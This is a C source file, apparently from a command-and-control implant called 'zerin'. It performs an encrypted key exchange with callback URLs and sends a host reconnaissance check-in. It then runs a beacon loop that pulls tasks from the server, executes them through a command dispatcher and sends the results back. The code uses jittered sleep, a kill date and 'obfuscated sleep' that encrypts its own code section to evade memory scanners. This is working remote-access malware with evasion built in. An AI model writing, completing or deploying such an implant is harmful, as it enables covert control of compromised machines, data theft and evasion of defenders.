#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

// Calculate sleep duration with jitter
static uint32_t calculate_sleep_ms(uint32_t interval_sec, uint32_t jitter_pct) {
    if (interval_sec > 86400) interval_sec = 86400;  // Cap at 24 hours
    if (jitter_pct == 0)
        return interval_sec * 1000;

    double jitter_range = (double)interval_sec * (double)jitter_pct / 100.0;
    double random_offset = (crypto_random_float() * 2.0 - 1.0) * jitter_range;
    double actual = (double)interval_sec + random_offset;
    if (actual < 1.0) actual = 1.0;

    return (uint32_t)(actual * 1000.0);
}

int zerin_key_exchange(zerin_agent_t *agent) {
    // Initialize key exchange
    key_exchange_t kx;
    if (key_exchange_init(&kx, agent->config.agent_pubkey) != 0)
        return ZERIN_ERR_CRYPTO;

    // Derive session key using server's public key
    if (key_exchange_derive(&kx, agent->config.server_pubkey) != 0) {
        secure_zero(&kx, sizeof(kx));
        return ZERIN_ERR_CRYPTO;
    }

    // Gather system info for checkin
    checkin_t checkin;
    recon_gather_checkin(&checkin, agent->config.agent_id,
                         agent->config.sleep_interval,
                         agent->config.jitter_percent,
                         agent->config.kill_date);

    // Serialize checkin
    buffer_t *checkin_buf = buffer_new(1024);
    if (!checkin_buf) return ZERIN_ERR_MEMORY;
    if (checkin_serialize(&checkin, checkin_buf) != 0) {
        buffer_free(checkin_buf);
        return ZERIN_ERR_PROTOCOL;
    }

    // Encrypt checkin with derived session key
    uint8_t nonce[ZERIN_NONCE_SIZE];
    if (crypto_random_bytes(nonce, ZERIN_NONCE_SIZE) != 0) {
        buffer_free(checkin_buf);
        return ZERIN_ERR_CRYPTO;
    }

    size_t encrypted_len = checkin_buf->len + CRYPTO_TAG_SIZE;
    uint8_t *encrypted = (uint8_t *)malloc(encrypted_len);
    if (!encrypted) { buffer_free(checkin_buf); return ZERIN_ERR_MEMORY; }

    if (aead_encrypt(kx.session_key, nonce, NULL, 0,
                     checkin_buf->data, checkin_buf->len, encrypted) != 0) {
        free(encrypted);
        buffer_free(checkin_buf);
        return ZERIN_ERR_CRYPTO;
    }
    buffer_free(checkin_buf);

    // Build key exchange wire message
    uint8_t *kx_wire = NULL;
    size_t kx_wire_len = 0;
    if (protocol_build_key_exchange(kx.agent_pubkey_hash, kx.ephemeral_pubkey,
                                    encrypted, encrypted_len, nonce,
                                    &kx_wire, &kx_wire_len) != 0) {
        free(encrypted);
        return ZERIN_ERR_PROTOCOL;
    }
    free(encrypted);

    // Send via transport — try each URL
    transport_t transport = transport_https;
    uint8_t *response = NULL;
    size_t response_len = 0;
    int connected = 0;

    for (uint32_t i = 0; i < agent->config.num_urls; i++) {
        if (transport.init(&transport, agent->config.callback_urls[i],
                           agent->config.user_agent) != 0)
            continue;

        if (transport_do_key_exchange(&transport, agent->config.callback_urls[i],
                                      kx_wire, kx_wire_len,
                                      &response, &response_len) == 0) {
            connected = 1;
            transport.cleanup(&transport);
            break;
        }
        transport.cleanup(&transport);
    }

    free(kx_wire);

    if (!connected) {
        secure_zero(&kx, sizeof(kx));
        return ZERIN_ERR_TRANSPORT;
    }

    // Store session key
    memcpy(agent->session_key, kx.session_key, ZERIN_KEY_SIZE);
    agent->session_established = true;
    agent->sequence_number = 1;

    secure_zero(&kx, sizeof(kx));
#ifdef _DEBUG
    if (response && response_len > 0) {
        printf("[DEBUG] Key exchange response received (%zu bytes), skipping parse\n", response_len);
    }
#endif
    if (response) free(response);

    return ZERIN_OK;
}

int zerin_beacon_loop(zerin_agent_t *agent) {
    // Pending results queue
    task_result_t *pending_results = NULL;
    uint32_t num_pending = 0;
    uint32_t pending_cap = 0;

    // Consecutive transport failure counter for exponential backoff.
    // On success, resets to 0. On failure, doubles the sleep up to 5 min.
    uint32_t consecutive_failures = 0;

    while (agent->running) {
        // Check kill date
        if (config_is_expired(&agent->config)) {
            agent->running = false;
            break;
        }

        // Build beacon envelope
        envelope_t env;
        memset(&env, 0, sizeof(env));
        strncpy(env.agent_id, agent->config.agent_id, 36);
        env.agent_id[36] = '\0';
        env.sequence_number = agent->sequence_number++;
        env.timestamp = platform_time_unix();

        if (num_pending > 0) {
            // Send task results
            env.message_type = MSG_TASK_RESULT;
            buffer_t *results_buf = buffer_new(4096);
            if (results_buf) {
                buffer_write_u32(results_buf, num_pending);
                for (uint32_t i = 0; i < num_pending; i++)
                    task_result_serialize(&pending_results[i], results_buf);
                env.payload = results_buf->data;
                env.payload_len = results_buf->len;

                // Cleanup pending
                for (uint32_t i = 0; i < num_pending; i++)
                    task_result_free(&pending_results[i]);
                num_pending = 0;

                // Send and get response (reuse buffer data pointer)
                uint8_t *beacon_wire = NULL;
                size_t beacon_wire_len = 0;
                if (protocol_build_beacon(agent->session_key, &env,
                                          &beacon_wire, &beacon_wire_len) != 0) {
                    // clean up and skip this beacon cycle
                    buffer_free(results_buf);
                    consecutive_failures++;
                    goto sleep;
                }
                // Send
                transport_t transport = transport_https;
                uint8_t *response = NULL;
                size_t response_len = 0;
                int result_sent = 0;

                for (uint32_t i = 0; i < agent->config.num_urls; i++) {
                    if (transport.init(&transport, agent->config.callback_urls[i],
                                       agent->config.user_agent) != 0)
                        continue;
                    if (transport_do_beacon(&transport, agent->config.callback_urls[i],
                                            beacon_wire, beacon_wire_len,
                                            &response, &response_len) == 0) {
                        result_sent = 1;
                        transport.cleanup(&transport);
                        break;
                    }
                    transport.cleanup(&transport);
                }
                free(beacon_wire);
                if (response) free(response);
                buffer_free(results_buf);

                if (result_sent)
                    consecutive_failures = 0;
                else
                    consecutive_failures++;
            }
        } else {
            // Request tasking
            env.message_type = MSG_TASK_REQUEST;
            env.payload = NULL;
            env.payload_len = 0;

            uint8_t *beacon_wire = NULL;
            size_t beacon_wire_len = 0;
            if (protocol_build_beacon(agent->session_key, &env,
                                      &beacon_wire, &beacon_wire_len) != 0)
                goto sleep;

            transport_t transport = transport_https;
            uint8_t *response = NULL;
            size_t response_len = 0;
            int sent = 0;

            for (uint32_t i = 0; i < agent->config.num_urls; i++) {
                if (transport.init(&transport, agent->config.callback_urls[i],
                                   agent->config.user_agent) != 0)
                    continue;
                if (transport_do_beacon(&transport, agent->config.callback_urls[i],
                                        beacon_wire, beacon_wire_len,
                                        &response, &response_len) == 0) {
                    sent = 1;
                    transport.cleanup(&transport);
                    break;
                }
                transport.cleanup(&transport);
            }
            free(beacon_wire);

            // Parse response
            if (sent && response && response_len > 0) {
                envelope_t resp_env;
                if (protocol_parse_beacon_response(agent->session_key,
                                                    response, response_len,
                                                    &resp_env) == 0) {
                    if (resp_env.message_type == MSG_TASK_RESPONSE && resp_env.payload) {
                        buffer_t task_buf;
                        task_buf.data = resp_env.payload;
                        task_buf.len = resp_env.payload_len;
                        task_buf.cap = resp_env.payload_len;
                        task_buf.pos = 0;

                        task_response_t task_resp;
                        if (task_response_deserialize(&task_buf, &task_resp) == 0) {
                            // Execute tasks and collect results
                            for (uint32_t i = 0; i < task_resp.num_tasks; i++) {
                                task_t *task = &task_resp.tasks[i];

                                // Handle special commands
                                if (strcmp(task->command, "sleep") == 0) {
                                    if (task->num_args >= 1) {
                                        int val = atoi(task->args[0]);
                                        if (val > 0 && val <= 86400)
                                            agent->config.sleep_interval = (uint32_t)val;
                                    }
                                    if (task->num_args >= 2) {
                                        int val = atoi(task->args[1]);
                                        if (val >= 0 && val <= 50)
                                            agent->config.jitter_percent = (uint32_t)val;
                                    }
                                    continue;
                                }
                                if (strcmp(task->command, "exit") == 0) {
                                    agent->running = false;
                                    task_response_free(&task_resp);
                                    if (resp_env.payload) free(resp_env.payload);
                                    if (response) free(response);
                                    goto done;
                                }

                                // Ensure space in results array
                                if (num_pending >= pending_cap) {
                                    pending_cap = pending_cap == 0 ? 16 : pending_cap * 2;
                                    task_result_t *new_results = (task_result_t *)realloc(
                                        pending_results,
                                        pending_cap * sizeof(task_result_t));
                                    if (!new_results) break;
                                    pending_results = new_results;
                                }

                                // Dispatch command
                                command_dispatch(task, &pending_results[num_pending], agent->cwd);
                                num_pending++;
                            }
                            task_response_free(&task_resp);
                        }
                    }
                    if (resp_env.payload) free(resp_env.payload);
                }
            }
            if (response) free(response);

            if (sent)
                consecutive_failures = 0;
            else
                consecutive_failures++;
        }

sleep:
        // If we have pending results, skip the sleep and send them
        // immediately on the next loop iteration.  This cuts task
        // round-trip from two beacon cycles down to one.
        if (num_pending > 0)
            continue;

        {
            uint32_t sleep_ms = calculate_sleep_ms(agent->config.sleep_interval,
                                                    agent->config.jitter_percent);
            // Exponential backoff on consecutive transport failures.
            // Doubles sleep each failure, capped at 5 minutes (300s).
            if (consecutive_failures > 0) {
                uint32_t backoff_mult = 1u << (consecutive_failures > 6 ? 6 : consecutive_failures);
                uint32_t backoff_ms = sleep_ms * backoff_mult;
                if (backoff_ms > 300000) backoff_ms = 300000;
                if (backoff_ms < sleep_ms) backoff_ms = 300000; // overflow guard
                sleep_ms = backoff_ms;
            }
            // After 10 consecutive failures, attempt session re-establishment.
            // Server may have restarted, invalidating our session key.
            if (consecutive_failures > 0 && consecutive_failures % 10 == 0) {
                if (zerin_key_exchange(agent) == ZERIN_OK) {
                    consecutive_failures = 0;
                }
            }
            // Use obfuscated sleep when session is established (encrypts
            // the .text section during sleep to evade memory scanners).
            if (agent->session_established)
                sleep_obfuscated(sleep_ms, agent->session_key);
            else
                platform_sleep_ms(sleep_ms);
        }
    }

done:
    // Cleanup pending results
    if (pending_results) {
        for (uint32_t i = 0; i < num_pending; i++)
            task_result_free(&pending_results[i]);
        free(pending_results);
    }

    return ZERIN_OK;
}
